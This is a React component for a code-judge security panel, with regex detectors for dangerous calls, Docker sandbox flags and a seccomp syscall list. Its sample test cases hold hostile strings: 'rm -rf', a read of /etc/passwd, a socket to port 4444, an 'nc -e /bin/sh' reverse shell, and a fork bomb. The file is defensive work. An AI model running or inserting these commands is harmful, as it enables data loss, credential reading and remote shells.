import React, { useState } from 'react';
import { ShieldCheck, Lock, AlertTriangle, CheckCircle2, ShieldAlert, Cpu, Code2, Terminal, Layers, Server, Sparkles, XCircle } from 'lucide-react';

interface ThreatRule {
  pattern: RegExp;
  reason: string;
}

const DANGEROUS_PATTERNS: Record<string, ThreatRule[]> = {
  python: [
    { pattern: /\bimport\s+os\b|\bfrom\s+os\b/i, reason: "OS Process Traversal (`import os`)" },
    { pattern: /\bimport\s+subprocess\b|\bfrom\s+subprocess\b/i, reason: "Subprocess Invocation (`subprocess`)" },
    { pattern: /\bimport\s+socket\b|\bfrom\s+socket\b/i, reason: "Arbitrary Socket Creation (`socket`)" },
    { pattern: /\bos\.system\(/i, reason: "Shell Command Execution (`os.system`)" },
    { pattern: /\bos\.fork\(/i, reason: "Process Forking (`os.fork`)" },
    { pattern: /\bexec\(|\beval\(/i, reason: "Dynamic Code Evaluation (`exec`/`eval`)" }
  ],
  cpp: [
    { pattern: /\bsystem\(/i, reason: "Shell Command Invocation (`system()`)" },
    { pattern: /\bfork\(/i, reason: "Process Forking (`fork()`)" },
    { pattern: /\bexecve\(|\bexecv\(/i, reason: "Binary Execution (`execve()`)" },
    { pattern: /#include\s*<sys\/socket\.h>/i, reason: "Raw Network Socket Header (`sys/socket.h`)" },
    { pattern: /\bptrace\(/i, reason: "Process Debugging/Tracing (`ptrace()`)" },
    { pattern: /\bunshare\(/i, reason: "Namespace Disassociation (`unshare()`)" }
  ],
  java: [
    { pattern: /Runtime\.getRuntime\(\)\.exec/i, reason: "Process Execution (`Runtime.exec`)" },
    { pattern: /ProcessBuilder/i, reason: "External Process Builder (`ProcessBuilder`)" },
    { pattern: /java\.net\.Socket/i, reason: "Network Socket Instantiation (`Socket`)" },
    { pattern: /System\.exit\(/i, reason: "JVM Process Termination (`System.exit`)" },
    { pattern: /sun\.misc\.Unsafe/i, reason: "Direct Memory Manipulation (`Unsafe`)" }
  ]
};

const SAMPLE_TEST_CASES = [
  {
    name: 'Python Malicious OS System Call',
    language: 'python',
    code: `import os\n\ndef execute_payload():\n    os.system("rm -rf /tmp/*")\n    print("System compromised")`
  },
  {
    name: 'Python Network Data Exfiltration',
    language: 'python',
    code: `import socket\n\ns = socket.socket(socket.AF_INET, socket.SOCK_STREAM)\ns.connect(("10.0.0.1", 4444))`
  },
  {
    name: 'C++ Shell Execution & Forking',
    language: 'cpp',
    code: `#include <iostream>\n#include <cstdlib>\n#include <unistd.h>\n\nint main() {\n    fork();\n    system("cat /etc/passwd");\n    return 0;\n}`
  },
  {
    name: 'Java Runtime Shell Command',
    language: 'java',
    code: `public class Main {\n    public static void main(String[] args) throws Exception {\n        Runtime.getRuntime().exec("nc -e /bin/sh 10.0.0.1 1337");\n    }\n}`
  },
  {
    name: 'Python Safe Solution (Two Sum)',
    language: 'python',
    code: `def two_sum(nums, target):\n    seen = {}\n    for i, num in enumerate(nums):\n        if target - num in seen:\n            return [seen[target - num], i]\n        seen[num] = i\n    return []`
  }
];

export const SecurityAuditPanel: React.FC = () => {
  const [selectedLang, setSelectedLang] = useState<string>('python');
  const [testCode, setTestCode] = useState<string>(SAMPLE_TEST_CASES[0].code);

  const rules = [
    {
      flag: '--network none',
      risk: 'Arbitrary Socket Creation & Data Exfiltration',
      explanation: 'Disables all network interfaces inside the container. User submissions cannot connect to internal services, fetch external malware, or send telemetry.',
      status: 'Enforced'
    },
    {
      flag: '--memory 256m --memory-swap 256m',
      risk: 'Host OOM Crash / Memory Limit Exceeded',
      explanation: 'Enforces strict cgroup RAM limit. Code attempting to allocate excess memory is terminated with OOM kill, returning Memory Limit Exceeded.',
      status: 'Enforced'
    },
    {
      flag: '--pids-limit 64',
      risk: 'Fork Bomb (:(){ :|:& };:) Denial of Service',
      explanation: 'Restricts total process creation. Fork bombs fail instantly without locking CPU cores or exhaustion of system process table.',
      status: 'Enforced'
    },
    {
      flag: '--read-only rootfs + tmpfs',
      risk: 'Filesystem Corruption & Malware Persistence',
      explanation: 'Root filesystem is mounted read-only. A small 64MB tmpfs with noexec, nosuid is provided for temporary compilation artifacts.',
      status: 'Enforced'
    },
    {
      flag: '--user 1000:1000 --cap-drop ALL',
      risk: 'Privilege Escalation & Kernel Exploits',
      explanation: 'Drops all Linux capabilities and executes as an unprivileged user (judgeuser), preventing container breakouts.',
      status: 'Enforced'
    },
    {
      flag: 'Host Wall-Clock Timeout',
      risk: 'Infinite Loops & Hanging Workers',
      explanation: 'The Python host process enforces a strict wall-clock timeout using docker-py stop/kill, guaranteeing container teardown even if internal code locks.',
      status: 'Enforced'
    }
  ];

  // Perform client-side static analysis check
  const activeRules = DANGEROUS_PATTERNS[selectedLang] || [];
  const detectedThreats = activeRules.filter((r) => r.pattern.test(testCode));
  const isFlagged = detectedThreats.length > 0;

  return (
    <div className="space-y-6">
      {/* Defense in Depth Architecture Header */}
      <div className="bg-slate-900 border border-slate-800 rounded-xl p-6 shadow-xl space-y-4">
        <div className="flex items-center justify-between border-b border-slate-800 pb-4">
          <div className="flex items-center gap-3">
            <div className="p-2.5 bg-emerald-500/10 border border-emerald-500/30 rounded-xl text-emerald-400">
              <ShieldCheck className="w-6 h-6" />
            </div>
            <div>
              <h2 className="text-lg font-bold text-white flex items-center gap-2">
                Phase 13: Multi-Layer Security Hardening & Pre-Execution AST Filter
              </h2>
              <p className="text-xs text-slate-400 mt-0.5">
                Defense-in-depth isolation matrix spanning pre-execution static analysis, Seccomp profile whitelisting, and cgroup container sandboxing.
              </p>
            </div>
          </div>
          <span className="text-xs font-mono bg-indigo-500/10 text-indigo-300 border border-indigo-500/30 px-3 py-1 rounded-full font-bold">
            Defense-In-Depth Active
          </span>
        </div>

        {/* 4-Layer Defense Grid */}
        <div className="grid grid-cols-1 sm:grid-cols-2 lg:grid-cols-4 gap-3 text-xs font-mono">
          <div className="p-3.5 bg-slate-950/80 border border-slate-800 rounded-xl space-y-1.5">
            <span className="text-slate-400 font-bold block text-[10px] uppercase">Layer 1: Static Analysis</span>
            <div className="font-bold text-emerald-400 text-sm">AST / Regex Scanner</div>
            <p className="text-[10px] text-slate-400 font-sans">Pre-filters process execution, socket calls, & system imports before container spawning.</p>
          </div>
          <div className="p-3.5 bg-slate-950/80 border border-slate-800 rounded-xl space-y-1.5">
            <span className="text-slate-400 font-bold block text-[10px] uppercase">Layer 2: Kernel Syscall Filter</span>
            <div className="font-bold text-indigo-400 text-sm">Seccomp Profile</div>
            <p className="text-[10px] text-slate-400 font-sans">Blocks ptrace, unshare, chmod, keyctl syscalls at Linux kernel interface level.</p>
          </div>
          <div className="p-3.5 bg-slate-950/80 border border-slate-800 rounded-xl space-y-1.5">
            <span className="text-slate-400 font-bold block text-[10px] uppercase">Layer 3: Container Sandbox</span>
            <div className="font-bold text-amber-400 text-sm">Docker CGroups/NS</div>
            <p className="text-[10px] text-slate-400 font-sans">Strict 256MB RAM limit, 64 PID cap, read-only rootfs, and disabled network interfaces.</p>
          </div>
          <div className="p-3.5 bg-slate-950/80 border border-slate-800 rounded-xl space-y-1.5">
            <span className="text-slate-400 font-bold block text-[10px] uppercase">Layer 4: Future Hypervisor</span>
            <div className="font-bold text-slate-300 text-sm">gVisor / Firecracker</div>
            <p className="text-[10px] text-slate-400 font-sans">User-space Go kernel (`runsc`) or hardware microVM virtualization for multi-tenant isolation.</p>
          </div>
        </div>
      </div>

      {/* Interactive Static Code Analyzer Testing Playground */}
      <div className="bg-slate-900 border border-slate-800 rounded-xl p-6 shadow-xl space-y-4">
        <div className="flex flex-col sm:flex-row sm:items-center justify-between gap-3 border-b border-slate-800 pb-4">
          <div className="flex items-center gap-2">
            <Code2 className="w-5 h-5 text-indigo-400" />
            <h3 className="text-base font-bold text-white">Interactive Pre-Execution Static Analysis Tester</h3>
          </div>

          <div className="flex items-center gap-2 font-mono text-xs">
            <span className="text-slate-400 text-[11px]">Load Sample Payload:</span>
            <select
              onChange={(e) => {
                const sample = SAMPLE_TEST_CASES[Number(e.target.value)];
                if (sample) {
                  setSelectedLang(sample.language);
                  setTestCode(sample.code);
                }
              }}
              className="bg-slate-800 border border-slate-700 text-xs text-slate-200 rounded-lg px-3 py-1.5 focus:outline-none font-mono"
            >
              {SAMPLE_TEST_CASES.map((s, idx) => (
                <option key={idx} value={idx}>
                  {s.name}
                </option>
              ))}
            </select>
          </div>
        </div>

        <div className="grid grid-cols-1 md:grid-cols-2 gap-4">
          {/* Source Code Input Area */}
          <div className="space-y-2">
            <div className="flex items-center justify-between text-xs font-mono text-slate-400">
              <span>Source Code Under Analysis</span>
              <div className="flex items-center gap-1.5">
                {['python', 'cpp', 'java'].map((lang) => (
                  <button
                    key={lang}
                    onClick={() => setSelectedLang(lang)}
                    className={`px-2 py-0.5 rounded text-[10px] uppercase font-bold border ${
                      selectedLang === lang
                        ? 'bg-indigo-600 border-indigo-500 text-white'
                        : 'bg-slate-800 border-slate-700 text-slate-400'
                    }`}
                  >
                    {lang}
                  </button>
                ))}
              </div>
            </div>
            <textarea
              value={testCode}
              onChange={(e) => setTestCode(e.target.value)}
              rows={9}
              className="w-full bg-slate-950 border border-slate-800 text-slate-200 font-mono text-xs p-3 rounded-xl focus:outline-none focus:ring-2 focus:ring-indigo-500 resize-none leading-relaxed"
              spellCheck={false}
            />
          </div>

          {/* Scanner Analysis Output */}
          <div className="bg-slate-950 border border-slate-800 rounded-xl p-4 flex flex-col justify-between space-y-3 font-mono">
            <div className="space-y-3">
              <div className="flex items-center justify-between border-b border-slate-800 pb-2">
                <span className="text-xs text-slate-400 uppercase font-semibold">Static AST/Regex Inspection Result</span>
                {isFlagged ? (
                  <span className="flex items-center gap-1 text-[11px] bg-rose-500/10 text-rose-400 border border-rose-500/30 px-2.5 py-0.5 rounded-full font-bold">
                    <XCircle className="w-3.5 h-3.5" /> BLOCKED (Threat Flagged)
                  </span>
                ) : (
                  <span className="flex items-center gap-1 text-[11px] bg-emerald-500/10 text-emerald-400 border border-emerald-500/30 px-2.5 py-0.5 rounded-full font-bold">
                    <CheckCircle2 className="w-3.5 h-3.5" /> PASSED TO SANDBOX
                  </span>
                )}
              </div>

              {isFlagged ? (
                <div className="space-y-2">
                  <span className="text-xs text-rose-300 font-bold block">Flagged Security Violations:</span>
                  {detectedThreats.map((threat, idx) => (
                    <div key={idx} className="p-2.5 bg-rose-950/30 border border-rose-500/30 rounded-lg text-xs space-y-1">
                      <div className="flex items-center justify-between text-rose-300 font-bold">
                        <span>Violation #{idx + 1}</span>
                        <span className="text-[10px] text-rose-400">Action: Pre-Execution Block</span>
                      </div>
                      <p className="text-slate-300 text-[11px]">{threat.reason}</p>
                    </div>
                  ))}
                </div>
              ) : (
                <div className="p-4 bg-emerald-950/20 border border-emerald-500/20 rounded-lg text-xs text-slate-300 space-y-1">
                  <div className="flex items-center gap-1.5 text-emerald-400 font-bold">
                    <Sparkles className="w-4 h-4" /> Static Analysis Clean
                  </div>
                  <p className="text-[11px] text-slate-400 leading-relaxed">
                    No banned system calls or dangerous modules detected. Code passed Layer 1 static analysis and is safe to enqueue for isolated Docker execution.
                  </p>
                </div>
              )}
            </div>

            <p className="text-[10px] text-slate-500 italic pt-2 border-t border-slate-900">
              💡 Static analysis is a defense-in-depth pre-filter. All code still executes within unprivileged isolated containers.
            </p>
          </div>
        </div>
      </div>

      {/* Seccomp Profile Whitelist Details */}
      <div className="bg-slate-900 border border-slate-800 rounded-xl p-6 shadow-xl space-y-4">
        <div className="flex items-center gap-2 border-b border-slate-800 pb-3">
          <Terminal className="w-5 h-5 text-indigo-400" />
          <h3 className="text-base font-bold text-white">Seccomp Linux Syscall Whitelist Profile</h3>
        </div>

        <div className="grid grid-cols-1 md:grid-cols-2 gap-4 text-xs font-mono">
          <div className="bg-slate-950 p-4 rounded-xl border border-slate-800 space-y-2">
            <span className="text-slate-400 font-bold text-[11px] uppercase block">Restricted System Calls (`SCMP_ACT_ERRNO`)</span>
            <div className="grid grid-cols-2 gap-2 text-[11px]">
              {['ptrace (Inspect processes)', 'unshare (Namespace alteration)', 'chmod/chown (Modify perms)', 'keyctl (Kernel keyring)', 'bpf (eBPF code load)', 'reboot (System shutdown)'].map((sc, i) => (
                <div key={i} className="p-2 bg-rose-500/10 border border-rose-500/20 text-rose-300 rounded">
                  ❌ {sc}
                </div>
              ))}
            </div>
          </div>

          <div className="bg-slate-950 p-4 rounded-xl border border-slate-800 space-y-2">
            <span className="text-slate-400 font-bold text-[11px] uppercase block">Allowed Standard Computational Syscalls</span>
            <div className="grid grid-cols-2 gap-2 text-[11px]">
              {['read / write (Standard I/O)', 'futex (Thread sync)', 'mmap / brk (Memory alloc)', 'exit_group (Clean exit)', 'clock_gettime (High-res time)', 'sysinfo (Memory stats)'].map((sc, i) => (
                <div key={i} className="p-2 bg-emerald-500/10 border border-emerald-500/20 text-emerald-300 rounded">
                  ✅ {sc}
                </div>
              ))}
            </div>
          </div>
        </div>
      </div>

      {/* Container Security Rules Grid */}
      <div className="bg-slate-900 border border-slate-800 rounded-xl p-6 shadow-xl space-y-4">
        <div className="flex items-center gap-3 border-b border-slate-800 pb-4">
          <div className="p-2 bg-amber-500/10 border border-amber-500/30 rounded-lg text-amber-400">
            <Lock className="w-5 h-5" />
          </div>
          <div>
            <h2 className="text-base font-bold text-white">Docker Sandboxing CGroups & Namespace Constraints</h2>
            <p className="text-xs text-slate-400 mt-0.5">
              Strict non-negotiable container flags enforced across every user submission.
            </p>
          </div>
        </div>

        <div className="grid grid-cols-1 md:grid-cols-2 gap-4">
          {rules.map((rule, idx) => (
            <div key={idx} className="bg-slate-800/40 border border-slate-700/60 rounded-xl p-4 space-y-2">
              <div className="flex items-center justify-between">
                <span className="font-mono text-xs font-bold text-indigo-300 bg-indigo-950/60 border border-indigo-500/30 px-2.5 py-1 rounded">
                  {rule.flag}
                </span>
                <span className="flex items-center gap-1 text-[10px] font-mono font-semibold bg-emerald-500/10 text-emerald-400 border border-emerald-500/30 px-2 py-0.5 rounded-full">
                  <CheckCircle2 className="w-3 h-3" />
                  {rule.status}
                </span>
              </div>

              <div className="text-xs font-semibold text-rose-300 flex items-center gap-1 mt-2">
                <AlertTriangle className="w-3.5 h-3.5" />
                Mitigates: {rule.risk}
              </div>

              <p className="text-xs text-slate-300 leading-relaxed">{rule.explanation}</p>
            </div>
          ))}
        </div>
      </div>

      {/* Future Work Architecture Note: MicroVM & gVisor */}
      <div className="bg-gradient-to-r from-slate-900 via-indigo-950/30 to-slate-900 border border-indigo-500/30 rounded-xl p-6 shadow-xl space-y-3">
        <div className="flex items-center gap-2 font-bold text-indigo-300 text-sm">
          <Server className="w-5 h-5 text-indigo-400" />
          <span>Future Work & Production Evolution: gVisor (`runsc`) & Firecracker MicroVMs</span>
        </div>
        <p className="text-xs text-slate-300 leading-relaxed">
          For production multi-tenant online judges (e.g., LeetCode, Codeforces), standard Docker containers share the host Linux kernel. To achieve true hypervisor isolation:
        </p>
        <div className="grid grid-cols-1 md:grid-cols-2 gap-3 text-xs font-mono pt-1">
          <div className="p-3 bg-slate-950 rounded-lg border border-slate-800 space-y-1">
            <span className="text-emerald-400 font-bold block">1. gVisor (`runsc` Sandboxed Runtime)</span>
            <p className="text-[11px] text-slate-400 font-sans">
              Intercepts application syscalls in user-space via a Go-implemented kernel wrapper. Prevents kernel exploit zero-days from affecting the host.
            </p>
          </div>
          <div className="p-3 bg-slate-950 rounded-lg border border-slate-800 space-y-1">
            <span className="text-indigo-400 font-bold block">2. Firecracker MicroVMs</span>
            <p className="text-[11px] text-slate-400 font-sans">
              Spawns ephemeral, hardware-virtualized KVM microVMs with dedicated guest kernels in under 5 milliseconds with minimal RAM overhead.
            </p>
          </div>
        </div>
      </div>
    </div>
  );
};
